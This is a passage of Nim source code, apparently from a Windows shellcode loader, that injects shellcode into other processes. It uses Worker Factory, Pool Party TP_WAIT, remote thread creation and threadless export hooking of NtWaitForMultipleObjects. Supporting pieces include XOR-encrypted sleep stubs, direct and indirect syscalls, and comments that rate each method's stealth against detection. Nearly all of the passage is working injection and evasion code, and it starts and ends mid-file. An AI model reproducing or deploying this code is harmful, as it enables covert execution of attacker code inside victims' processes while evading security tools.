          if wfSnapshot == INVALID_HANDLE_VALUE:
            quit(1)

          var wfPE32: PROCESSENTRY32
          wfPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var wfPID: DWORD = 0
          if Process32First(wfSnapshot, addr wfPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr wfPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                wfPID = wfPE32.th32ProcessID
                break
              if Process32Next(wfSnapshot, addr wfPE32) == 0:
                break

          CloseHandle(wfSnapshot)

          if wfPID == 0:
            quit(1)

          # Call Worker Factory + RWX Hunter
          if not workerFactoryRWXHunter(shellcode, wfPID):
            quit(1)

          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_WORKER_FACTORY:
          # === WORKER FACTORY (9/10 STEALTH) ===
          when defined(VERBOSE):
            echo "[*] === WORKER FACTORY (9/10 STEALTH) ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"

          when INJECT_PROCESS_NAME == "":
            {.fatal: "Worker Factory requires --inject-process <process_name>".}

          # Find target process
          let wfSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if wfSnapshot == INVALID_HANDLE_VALUE:
            quit(1)

          var wfPE32: PROCESSENTRY32
          wfPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var wfPID: DWORD = 0
          if Process32First(wfSnapshot, addr wfPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr wfPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                wfPID = wfPE32.th32ProcessID
                break
              if Process32Next(wfSnapshot, addr wfPE32) == 0:
                break

          CloseHandle(wfSnapshot)

          if wfPID == 0:
            quit(1)

          # Optionally wrap shellcode with CoE wrapper if --coe-wrapper flag enabled
          when USE_COE_WRAPPER:
            when defined(VERBOSE):
              echo "[*] CoE wrapper enabled - wrapping shellcode"

            var wfCoeBytes: seq[byte] = @[
              0xE8'u8, 0x02'u8, 0x00'u8, 0x00'u8, 0x00'u8,  # call +2
              0xEB'u8, 0xFE'u8                               # jmp $ (infinite loop)
            ]
            let wfWrappedShellcode = wfCoeBytes & shellcode

            when defined(VERBOSE):
              echo &"[*] Wrapped shellcode with 7-byte CoE stub: {wfWrappedShellcode.len} bytes total"

            if not workerFactoryRemote(wfWrappedShellcode, wfPID):
              quit(1)
          else:
            when defined(VERBOSE):
              echo "[*] CoE wrapper disabled - using raw shellcode"

            if not workerFactoryRemote(shellcode, wfPID):
              quit(1)

          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        # === POOL PARTY TP_WAIT + CARO-XOR2 INJECTION (9/10 stealth) ===
        elif USE_POOL_PARTY_WAIT and USE_CARO_INLINE:
          when defined(debugPoolParty):
            echo "[*] === POOL PARTY TP_WAIT + CARO-XOR2 INJECTION MODE ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"
            echo &"[*] Caro-Kann Inline (polymorphic) sleep: {CARO_SLEEP_MS}ms"
            echo "[*] Two-stage memory: RW encrypted + RX inline stub"

          # Pool Party REQUIRES inject-process
          when INJECT_PROCESS_NAME == "":
            {.fatal: "Pool Party requires --inject-process <process_name>".}

          # Find target process by name
          let poolPartySnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if poolPartySnapshot == INVALID_HANDLE_VALUE:
            when defined(debugPoolParty):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var poolPartyPE32: PROCESSENTRY32
          poolPartyPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var poolPartyPID: DWORD = 0
          if Process32First(poolPartySnapshot, addr poolPartyPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr poolPartyPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                poolPartyPID = poolPartyPE32.th32ProcessID
                when defined(debugPoolParty):
                  echo &"[+] Found process: {procName} (PID: {poolPartyPID})"
                break
              if Process32Next(poolPartySnapshot, addr poolPartyPE32) == 0:
                break

          CloseHandle(poolPartySnapshot)

          if poolPartyPID == 0:
            when defined(debugPoolParty):
              echo &"[!] Failed to find process: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process with full access
          let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, poolPartyPID)
          if hProcess == 0:
            when defined(debugPoolParty):
              echo &"[!] OpenProcess failed: {GetLastError()}"
            quit(1)

          when defined(debugPoolParty):
            echo &"[+] Opened process handle: 0x{hProcess.toHex()}"

          # Generate random XOR key
          let xorKey = cast[uint32](rand(high(int)))

          # Call Pool Party + Caro-XOR2 injection
          if not poolPartyCaroKannXor2Remote(hProcess, shellcode, xorKey, cast[uint32](CARO_SLEEP_MS)):
            when defined(debugPoolParty):
              echo "[!] Pool Party + Caro-XOR2 injection failed"
            quit(1)

          when defined(debugPoolParty):
            echo "[+] Pool Party + Caro-XOR2 injection completed successfully"

          quit(0)  # EXIT - do not fall through to other injection methods

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        # === POOL PARTY TP_WAIT INJECTION (8/10 stealth) ===
        elif USE_POOL_PARTY_WAIT and USE_CARO_KANN:
          # === POOL PARTY TP_WAIT + CARO-KANN INJECTION ===
          when defined(debugPoolParty):
            echo "[*] === POOL PARTY TP_WAIT + CARO-KANN INJECTION MODE ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"
            echo &"[*] Caro-Kann sleep: {CARO_SLEEP_MS}ms"

          # Pool Party REQUIRES inject-process
          when INJECT_PROCESS_NAME == "":
            {.fatal: "Pool Party requires --inject-process <process_name>".}

          # Find target process by name
          let poolPartySnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if poolPartySnapshot == INVALID_HANDLE_VALUE:
            when defined(debugPoolParty):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var poolPartyPE32: PROCESSENTRY32
          poolPartyPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var poolPartyPID: DWORD = 0
          if Process32First(poolPartySnapshot, addr poolPartyPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr poolPartyPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                poolPartyPID = poolPartyPE32.th32ProcessID
                when defined(debugPoolParty):
                  echo &"[+] Found process: {procName} (PID: {poolPartyPID})"
                break
              if Process32Next(poolPartySnapshot, addr poolPartyPE32) == 0:
                break

          CloseHandle(poolPartySnapshot)

          if poolPartyPID == 0:
            when defined(debugPoolParty):
              echo &"[!] Failed to find process: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process with full access
          let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, poolPartyPID)
          if hProcess == 0:
            when defined(debugPoolParty):
              echo &"[!] OpenProcess failed: {GetLastError()}"
            quit(1)

          when defined(debugPoolParty):
            echo &"[+] Opened process handle: 0x{hProcess.toHex()}"

          # Generate random XOR key
          let xorKey = cast[uint32](rand(high(int)))

          # Call Pool Party + Caro-Kann injection
          if not poolPartyCaroKannRemote(hProcess, shellcode, xorKey, cast[uint32](CARO_SLEEP_MS)):
            when defined(debugPoolParty):
              echo "[!] Pool Party + Caro-Kann injection failed"
            quit(1)

          when defined(debugPoolParty):
            echo "[+] Pool Party + Caro-Kann injection completed successfully"

          quit(0)  # EXIT - do not fall through to other injection methods

          # Unreachable dummy declarations for compiler (needed for MODE 1/MODE 2 code below)
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_POOL_PARTY_WAIT:
          # === POOL PARTY TP_WAIT INJECTION ===
          when defined(debugPoolParty):
            echo "[*] === POOL PARTY TP_WAIT INJECTION MODE ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"

          # Pool Party REQUIRES inject-process
          when INJECT_PROCESS_NAME == "":
            {.fatal: "Pool Party requires --inject-process <process_name>".}

          # Find target process by name
          let poolPartySnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if poolPartySnapshot == INVALID_HANDLE_VALUE:
            when defined(debugPoolParty):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var poolPartyPE32: PROCESSENTRY32
          poolPartyPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var poolPartyPID: DWORD = 0
          if Process32First(poolPartySnapshot, addr poolPartyPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr poolPartyPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                poolPartyPID = poolPartyPE32.th32ProcessID
                when defined(debugPoolParty):
                  echo &"[+] Found process: {procName} (PID: {poolPartyPID})"
                break
              if Process32Next(poolPartySnapshot, addr poolPartyPE32) == 0:
                break

          CloseHandle(poolPartySnapshot)

          if poolPartyPID == 0:
            when defined(debugPoolParty):
              echo &"[!] Failed to find process: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process with full access
          let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, poolPartyPID)
          if hProcess == 0:
            when defined(debugPoolParty):
              echo &"[!] OpenProcess failed: {GetLastError()}"
            quit(1)

          when defined(debugPoolParty):
            echo &"[+] Opened process handle: 0x{hProcess.toHex()}"

          # Step 1: Prepare shellcode wrapper for CoE (Continuation of Execution)
          # Standard shellcode returns after execution, which crashes Pool Party callbacks
          # Minimal wrapper: no function prologue to avoid interfering with thread pool callback context
          var poolPartyWrapper: array[14, byte] = [
            # Load shellcode address (will be patched at runtime)
            0x48'u8, 0xB8'u8,                          # mov rax, imm64
            0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <address low 32 bits>
            0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <address high 32 bits>
            # Call user's shellcode
            0xFF'u8, 0xD0'u8,                          # call rax
            # Infinite loop (CoE - prevents callback return)
            0xEB'u8, 0xFE'u8                           # jmp $ (infinite loop)
          ]

          when defined(debugPoolParty):
            echo &"[*] Using shellcode wrapper for CoE"
            echo &"[*] Wrapper size: {poolPartyWrapper.len} bytes"
            echo &"[*] Shellcode size: {shellcode.len} bytes"
            echo &"[*] Total allocation: {poolPartyWrapper.len + shellcode.len} bytes"

          # Step 2: Allocate memory for wrapper + shellcode
          let totalSize = poolPartyWrapper.len + shellcode.len
          var remoteWrapper: PVOID
          remoteWrapper = VirtualAllocEx(hProcess, NULL, totalSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if remoteWrapper == nil:
            when defined(debugPoolParty):
              echo &"[!] VirtualAllocEx failed: {GetLastError()}"
            quit(1)

          # Step 3: Patch wrapper with shellcode address
          # Shellcode will be placed right after wrapper in memory
          let remoteShellcodeAddr = cast[uint64](remoteWrapper) + poolPartyWrapper.len.uint64
          copyMem(addr poolPartyWrapper[2], addr remoteShellcodeAddr, 8)

          when defined(debugPoolParty):
            echo &"[*] Wrapper address: 0x{cast[uint64](remoteWrapper).toHex()}"
            echo &"[*] Shellcode address: 0x{remoteShellcodeAddr.toHex()}"

          # Step 4: Write wrapper to target process
          var poolPartyBytesWritten: SIZE_T
          if WriteProcessMemory(hProcess, remoteWrapper, addr poolPartyWrapper[0], poolPartyWrapper.len, addr poolPartyBytesWritten) == 0:
            when defined(debugPoolParty):
              echo &"[!] WriteProcessMemory (wrapper) failed: {GetLastError()}"
            quit(1)

          # Step 5: Write shellcode right after wrapper
          let remoteShellcodePtr = cast[PVOID](remoteShellcodeAddr)
          if WriteProcessMemory(hProcess, remoteShellcodePtr, addr shellcode[0], shellcode.len, addr poolPartyBytesWritten) == 0:
            when defined(debugPoolParty):
              echo &"[!] WriteProcessMemory (shellcode) failed: {GetLastError()}"
            quit(1)

          # Step 6: Change permissions to executable
          var poolPartyOldProtect: DWORD
          if VirtualProtectEx(hProcess, remoteWrapper, totalSize, PAGE_EXECUTE_READ, addr poolPartyOldProtect) == 0:
            when defined(debugPoolParty):
              echo &"[!] VirtualProtectEx failed: {GetLastError()}"
            quit(1)

          when defined(debugPoolParty):
            echo &"[+] Wrapper + shellcode written successfully"

          # Step 2: Sleep for stability
          Sleep(100)

          # Step 3: Hijack IoCompletion handle
          let hIoCompletion = hijackProcessIoPort(hProcess)
          if hIoCompletion == cast[HANDLE](-1):
            when defined(debugPoolParty):
              echo "[!] Failed to hijack IoCompletion handle"
            quit(1)

          when defined(debugPoolParty):
            echo &"[+] Hijacked IoCompletion handle: 0x{hIoCompletion.toHex()}"

          # Step 4: Perform TP_WAIT injection (callback points to wrapper, not shellcode!)
          if not poolPartyWaitRemote(hProcess, remoteWrapper, hIoCompletion):
            when defined(debugPoolParty):
              echo "[!] Pool Party TP_WAIT injection failed"
            quit(1)

          when defined(debugPoolParty):
            echo "[+] Pool Party TP_WAIT injection completed successfully"

          quit(0)  # EXIT - do not fall through to other injection methods

          # Unreachable dummy declarations for compiler (needed for MODE 1/MODE 2 code below)
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_THREADLESS:
          # === THREADLESS INJECTION (Remote only - no CreateThread!) ===
          when defined(VERBOSE):
            echo "[*] === THREADLESS INJECTION MODE ==="
            when USE_MODULE_STOMPING and USE_CARO_KANN:
              echo "[*] ThreadlessStompingKann: Threadless + Module Stomping + Caro-Kann (LEGENDARY 11.5/10!)"
            elif USE_MODULE_STOMPING and USE_CARO_INLINE:
              echo "[*] Threadless + Module Stomping + Caro-Inline (runtime polymorphic stub)"
            elif USE_MODULE_STOMPING:
              echo "[*] Threadless + Module Stomping"
            elif USE_CARO_INLINE:
              echo "[*] Threadless + Caro-Inline (runtime polymorphic stub)"
            elif USE_CARO_KANN:
              echo "[*] Threadless + Caro-Kann"
            else:
              echo "[*] Plain Threadless Injection"

          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        else:
          # === PLAIN REMOTE INJECTION (without WTH or Caro-Kann) ===
          when defined(VERBOSE):
            echo "[*] Using plain remote injection"

          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        # MODE 1: Spawn new process
        when SPAWN_PROCESS_PATH != "":
          when defined(VERBOSE):
            echo &"[*] Spawning process: {SPAWN_PROCESS_PATH}"

          when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
            pi = spawnSuspended(SPAWN_PROCESS_PATH)
            if pi.hProcess == 0:
              when defined(VERBOSE): echo "[!] CreateProcess failed"
              quit(1)
          else:
            var si: STARTUPINFOA
            si.cb = cast[DWORD](sizeof(STARTUPINFOA))

            var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
            cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
            cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

            if CreateProcessA(
              nil,
              cast[LPSTR](addr cmdLine[0]),
              nil,
              nil,
              FALSE,
              CREATE_SUSPENDED,
              nil,
              nil,
              addr si,
              addr pi
            ) == 0:
              when defined(VERBOSE):
                echo &"[!] CreateProcess failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Spawned process PID: {pi.dwProcessId}"

          targetHandle = pi.hProcess

        # MODE 2: Inject into existing process
        elif INJECT_PROCESS_NAME != "":
          when defined(VERBOSE):
            echo &"[*] Finding process: {INJECT_PROCESS_NAME}"

          # Get current username for filtering
          var currentUser: array[256, char]
          var userSize: DWORD = 256
          if GetUserNameA(cast[LPSTR](addr currentUser), addr userSize) == 0:
            when defined(VERBOSE):
              echo &"[!] GetUserName failed: {GetLastError()}"
            quit(1)

          let currentUsername = ($cast[cstring](addr currentUser)).toLowerAscii()
          when defined(VERBOSE):
            echo &"[*] Current user: {currentUsername}"

          # Enumerate processes
          let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if hSnapshot == INVALID_HANDLE_VALUE:
            when defined(VERBOSE):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var pe32: PROCESSENTRY32
          pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var foundPID: DWORD = 0
          if Process32First(hSnapshot, addr pe32) != 0:
            while true:
              let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                # Check if same user
                let hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe32.th32ProcessID)
                if hProc != 0:
                  var hToken: HANDLE
                  if OpenProcessToken(hProc, TOKEN_QUERY, addr hToken) != 0:
                    var userInfo: array[1024, byte]
                    var returnLength: DWORD
                    if GetTokenInformation(hToken, cast[TOKEN_INFORMATION_CLASS](1), cast[PVOID](addr userInfo), 1024, addr returnLength) != 0:
                      var userName: array[256, char]
                      var userNameSize: DWORD = 256
                      var domainName: array[256, char]
                      var domainSize: DWORD = 256
                      var sidType: SID_NAME_USE

                      let pTokenUser = cast[ptr TOKEN_USER](addr userInfo)
                      if LookupAccountSidA(nil, pTokenUser.User.Sid, cast[LPSTR](addr userName), addr userNameSize,
                                          cast[LPSTR](addr domainName), addr domainSize, addr sidType) != 0:
                        let procUsername = ($cast[cstring](addr userName)).toLowerAscii()
                        if procUsername == currentUsername:
                          foundPID = pe32.th32ProcessID
                          when defined(VERBOSE):
                            echo &"[+] Found matching process: {procName} (PID {foundPID}, User: {procUsername})"
                          CloseHandle(hToken)
                          CloseHandle(hProc)
                          break
                    CloseHandle(hToken)
                  CloseHandle(hProc)

              if Process32Next(hSnapshot, addr pe32) == 0:
                break

          CloseHandle(hSnapshot)

          if foundPID == 0:
            when defined(VERBOSE):
              echo &"[!] No matching process found for {INJECT_PROCESS_NAME} with user {currentUsername}"
            quit(1)

          pi.dwProcessId = foundPID

          # Open process handle with syscalls for stealth
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            # Use NtOpenProcess syscall for stealth
            var clientId: CLIENT_ID
            clientId.UniqueProcess = cast[HANDLE](foundPID)
            clientId.UniqueThread = 0

            var oa: OBJECT_ATTRIBUTES
            oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
            oa.RootDirectory = 0
            oa.ObjectName = nil
            oa.Attributes = 0
            oa.SecurityDescriptor = nil
            oa.SecurityQualityOfService = nil

            let status = NtOpenProcess(addr targetHandle, PROCESS_ALL_ACCESS, addr oa, addr clientId)
            if status != 0:
              when defined(VERBOSE):
                echo &"[!] NtOpenProcess failed for PID {foundPID}: {status:#x}"
              quit(1)
          else:
            # Fallback to WinAPI
            targetHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, foundPID)
            if targetHandle == 0:
              when defined(VERBOSE):
                echo &"[!] OpenProcess failed: {GetLastError()}"
              quit(1)

          when defined(VERBOSE):
            when USE_INDIRECT_SYSCALLS:
              echo &"[+] NtOpenProcess (indirect syscall) success - handle: {targetHandle:#x}"
            elif USE_DIRECT_SYSCALLS:
              echo &"[+] NtOpenProcess (direct syscall) success - handle: {targetHandle:#x}"
            else:
              echo &"[+] Opened process handle: {targetHandle:#x}"

        when not USE_THREADLESS:
          # === PLAIN INJECTION: Allocate + Write + CreateThread ===
          # Allocate memory in target process
          var baseAddr: PVOID = nil
          var regionSize: SIZE_T = cast[SIZE_T](shellcode.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            when defined(VERBOSE):
              echo "[*] Allocating memory in target process with NtAllocateVirtualMemory..."

            let status1 = NtAllocateVirtualMemory(
              targetHandle,
              addr baseAddr,
              0,
              addr regionSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE  # RW first, then protect to RX after writing
            )

            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] NtAllocateVirtualMemory success: {status1:#x}"
              echo &"[+] Allocated memory at: {cast[int](baseAddr):#x}"
          else:
            baseAddr = VirtualAllocEx(targetHandle, nil, regionSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if baseAddr == nil:
              when defined(VERBOSE):
                echo &"[!] VirtualAllocEx failed: {GetLastError()}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] Allocated memory at: {cast[int](baseAddr):#x}"

          # Write shellcode to target process
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            when defined(VERBOSE):
              echo "[*] Writing shellcode with NtWriteVirtualMemory..."

            var bytesWritten: SIZE_T = 0
            let status2 = NtWriteVirtualMemory(
              targetHandle,
              baseAddr,
              unsafeAddr shellcode[0],
              cast[SIZE_T](shellcode.len),
              addr bytesWritten
            )

            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtWriteVirtualMemory failed: {status2:#x}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] NtWriteVirtualMemory success: {status2:#x}"
              echo &"[+] Wrote {bytesWritten} bytes"
          else:
            var bytesWritten: SIZE_T = 0
            if WriteProcessMemory(targetHandle, baseAddr, unsafeAddr shellcode[0], cast[SIZE_T](shellcode.len), addr bytesWritten) == 0:
              when defined(VERBOSE):
                echo &"[!] WriteProcessMemory failed: {GetLastError()}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] Wrote {bytesWritten} bytes to target process"

          # Protect memory to RX
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            when defined(VERBOSE):
              echo "[*] Protecting memory to RX with NtProtectVirtualMemory..."

            var oldProtect: ULONG
            var protectSize: SIZE_T = regionSize
            var protectAddr: PVOID = baseAddr

            let status2b = NtProtectVirtualMemory(
              targetHandle,
              addr protectAddr,
              addr protectSize,
              PAGE_EXECUTE_READ,
              addr oldProtect
            )

            if status2b != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory failed: {status2b:#x}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] NtProtectVirtualMemory success: {status2b:#x}"
          else:
            var oldProtect: DWORD
            if VirtualProtectEx(targetHandle, baseAddr, regionSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
              when defined(VERBOSE):
                echo &"[!] VirtualProtectEx failed: {GetLastError()}"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Changed remote memory protection to RX"

          # Create remote thread
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            when defined(VERBOSE):
              echo "[*] Creating remote thread with NtCreateThreadEx..."

            var hThread: HANDLE
            let status3 = NtCreateThreadEx(
              addr hThread,
              0x1FFFFF,  # THREAD_ALL_ACCESS (match Caro-Kann)
              nil,
              targetHandle,
              baseAddr,
              nil,
              0,  # CREATE_IMMEDIATELY (match Caro-Kann)
              0,
              0,
              0,
              nil
            )

            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtCreateThreadEx failed: {status3:#x}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] NtCreateThreadEx success: {status3:#x}"
              echo &"[+] Remote thread created: {hThread:#x}"
          else:
            var hThread: HANDLE = CreateRemoteThread(
              targetHandle,
              nil,
              0,
              cast[LPTHREAD_START_ROUTINE](baseAddr),
              nil,
              0,
              nil
            )

            if hThread == 0:
              when defined(VERBOSE):
                echo &"[!] CreateRemoteThread failed: {GetLastError()}"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] Remote thread created: {hThread:#x}"

          # Resume spawned process if needed
          when SPAWN_PROCESS_PATH != "":
            when defined(VERBOSE):
              echo "[*] Resuming spawned process main thread..."
            discard ResumeThread(pi.hThread)
            CloseHandle(pi.hThread)

          # Close handles (only for plain injection)
          CloseHandle(targetHandle)

          when defined(VERBOSE):
            echo "[+] Plain remote injection complete"

        else:  # USE_THREADLESS
          # === THREADLESS-SPECIFIC LOGIC STARTS HERE ===
          # Declare variables used throughout threadless injection
          var bytesWritten: SIZE_T

          # Step 1: Find target export to hook (NtWaitForMultipleObjects is frequently called)
          const TARGET_EXPORT = "NtWaitForMultipleObjects"
          let exportAddr = getRemoteExportAddress(targetHandle, "ntdll.dll", TARGET_EXPORT)

          if exportAddr == 0:
            when defined(VERBOSE):
              echo &"[!] Failed to find {TARGET_EXPORT} export"
            quit(1)

          # Step 2: Read original 8 bytes from export (5-byte hook, loader restores 8)
          var originalBytes: uint64
          var bytesRead: SIZE_T
          if ReadProcessMemory(targetHandle, cast[LPCVOID](exportAddr), addr originalBytes, 8, addr bytesRead) == 0:
            when defined(VERBOSE):
              echo "[!] Failed to read original export bytes"
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Read 8 bytes from export at 0x{exportAddr:016x}"

          # Step 3: Generate payload - supports both plain and Caro-Inline
          var loaderPayload: seq[byte]

          when USE_CARO_INLINE:
            # === THREADLESS + CARO-INLINE: Two-stage encrypted execution ===
            when defined(VERBOSE):
              echo "[*] Threadless + Caro-Inline (5-byte relative call to encrypted payload)"
              echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

            # Generate random XOR key
            var xorKey: uint32 = cast[uint32](rand(high(int)))

            # Encrypt shellcode with XOR32
            let encryptedShellcode = xorEncrypt32(shellcode, xorKey)

            when defined(VERBOSE):
              echo &"[+] XOR32 encrypted {shellcode.len} bytes with key 0x{xorKey:08X}"

            # Allocate RW memory for encrypted shellcode (anywhere in target process)
            var shellcodeAddr: PVOID = nil
            var shellcodeSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

            when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
              let allocStatus = NtAllocateVirtualMemory(targetHandle, addr shellcodeAddr, 0,
                                                        addr shellcodeSize, MEM_COMMIT or MEM_RESERVE,
                                                        PAGE_READWRITE)
              if allocStatus != 0:
                when defined(VERBOSE):
                  echo &"[!] NtAllocateVirtualMemory failed: 0x{allocStatus:08X}"
                quit(1)
            else:
              shellcodeAddr = VirtualAllocEx(targetHandle, nil, shellcodeSize,
                                            MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
              if shellcodeAddr == nil:
                when defined(VERBOSE):
                  echo &"[!] VirtualAllocEx failed: {GetLastError()}"
                quit(1)

            when defined(VERBOSE):
              echo &"[+] Allocated RW memory for encrypted shellcode at 0x{cast[uint64](shellcodeAddr):016x}"

            # Write encrypted shellcode to RW memory
            when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
              let writeStatus = NtWriteVirtualMemory(targetHandle, shellcodeAddr,
                                                     unsafeAddr encryptedShellcode[0],
                                                     cast[SIZE_T](encryptedShellcode.len),
                                                     addr bytesWritten)
              if writeStatus != 0:
                when defined(VERBOSE):
                  echo &"[!] NtWriteVirtualMemory failed: 0x{writeStatus:08X}"
                quit(1)
            else:
              if WriteProcessMemory(targetHandle, shellcodeAddr, unsafeAddr encryptedShellcode[0],
                                   SIZE_T(encryptedShellcode.len), addr bytesWritten) == 0:
                when defined(VERBOSE):
                  echo &"[!] WriteProcessMemory failed: {GetLastError()}"
                quit(1)

            when defined(VERBOSE):
              echo &"[+] Wrote {bytesWritten} bytes of encrypted shellcode"

            # Get Sleep address (kernel32.dll is at same base for KnownDLLs)
            when defined(iatHashing):
              let sleepAddr = cast[pointer](getSleep())
              let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))
            else:
              let sleepAddr = cast[pointer](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
              let ntProtectAddr = cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory"))

            when defined(VERBOSE):
              echo &"[*] Sleep address: 0x{cast[uint64](sleepAddr):016x}"
              echo &"[*] NtProtectVirtualMemory address: 0x{cast[uint64](ntProtectAddr):016x}"

            # Generate Caro-Inline stub
            let caroInlineStub = generateCaroKannStub(
              shellcodeAddr,
              encryptedShellcode.len,
              xorKey,
              CARO_SLEEP_MS,
              sleepAddr,
              ntProtectAddr
            )

            when defined(VERBOSE):
              echo &"[+] Generated Caro-Inline stub: {caroInlineStub.len} bytes"

            # Generate combined threadless + caro-inline payload
            loaderPayload = generateLoaderWithCaroInline(originalBytes, caroInlineStub)

          else:
            # === PLAIN THREADLESS: Original POC approach ===
            when defined(VERBOSE):
              echo "[*] Plain threadless injection (5-byte relative call)"

            # Generate loader stub + shellcode combined
            loaderPayload = generateLoaderWithShellcode(originalBytes, shellcode)

            when defined(VERBOSE):
              echo &"[*] Loader + shellcode size: {loaderPayload.len} bytes"

          # Find memory hole within 2GB of export (required for relative call)
          let loaderAddr = findMemoryHole(targetHandle, exportAddr, loaderPayload.len)
          if loaderAddr == 0:
            when defined(VERBOSE):
              echo "[!] Failed to find memory hole within 2GB of export"
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated loader at 0x{loaderAddr:016x}"

          # Write loader + shellcode
          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let loaderWriteStatus = NtWriteVirtualMemory(targetHandle, cast[PVOID](loaderAddr),
                                                   addr loaderPayload[0], SIZE_T(loaderPayload.len), addr bytesWritten)
            if loaderWriteStatus != 0:
              when defined(VERBOSE):
                echo &"[!] Failed to write loader: {loaderWriteStatus:#x}"
              quit(1)
          else:
            if WriteProcessMemory(targetHandle, cast[LPVOID](loaderAddr),
                                  addr loaderPayload[0], SIZE_T(loaderPayload.len), addr bytesWritten) == 0:
              when defined(VERBOSE):
